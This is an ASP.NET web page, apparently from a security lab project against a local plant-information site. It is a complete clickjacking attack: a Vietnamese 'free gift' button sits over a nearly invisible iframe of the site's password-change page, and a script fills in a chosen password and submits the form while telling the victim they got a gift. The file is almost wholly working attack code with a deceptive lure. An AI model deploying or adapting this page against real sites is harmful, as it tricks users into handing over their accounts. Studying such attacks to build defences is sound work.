<%@ Page Language="C#" AutoEventWireup="true" CodeBehind="Clickjacking_POST.aspx.cs" Inherits="Website_Thongtincaythuocnam.Acctack.Index_Clickjacking" %>
<!DOCTYPE html>
<html>
<head>
  <title>Nhận quà miễn phí</title>
  <style>
    body {
      text-align: center;
      padding-top: 100px;
      background-color: #f4fff4;
    }

    h1 {
      color: green;
    }

    #fakeButton {
      padding: 15px 30px;
      font-size: 20px;
      background-color: #28a745;
      color: white;
      border: none;
      border-radius: 8px;
      cursor: pointer;
      position: relative;
      z-index: 2;
    }

    #victimFrame {
      position: absolute;
      top: 0;
      left: 50%;
      transform: translateX(-50%);
      opacity: 0.01;
      z-index: 1;
      width: 1000px;
      height: 1000px;
      pointer-events: auto;
    }

    .container {
      position: relative;
      display: inline-block;
    }
  </style>
</head>
<body>

  <h1>🎁 Nhận phần quà đặc biệt!</h1>
  <p>Chỉ cần click vào nút bên dưới để xác nhận</p>

  <div class="container">
    <button id="fakeButton" onclick="submitFake()">Nhận quà</button>
    <iframe id="victimFrame" src="http://localhost:51219/EditPassword.aspx"></iframe>
  </div>

  <script>
      function submitFake() {
          try {
            const iframe = document.getElementById("victimFrame");
            const innerDoc = iframe.contentDocument || iframe.contentWindow.document;

            const passField = innerDoc.querySelector("#txtpassword");
            const confirmField = innerDoc.querySelector("#txtconfirmPassword");
            const btn = innerDoc.querySelector("#btnEditPassword");

              if (passField && confirmField && btn) {
                  passField.value = "trung123";
                  confirmField.value = "trung123";
                  btn.click(); // tự động submit form đổi mật khẩu
                  alert("Bạn đã nhận quà thành công! 🎁");
              } else {
                  alert("Không tìm thấy các trường mật khẩu.");
              }
          } catch (e) {
              alert("Trình duyệt đã chặn truy cập.");
          }
      }
  </script>
</body>
</html>
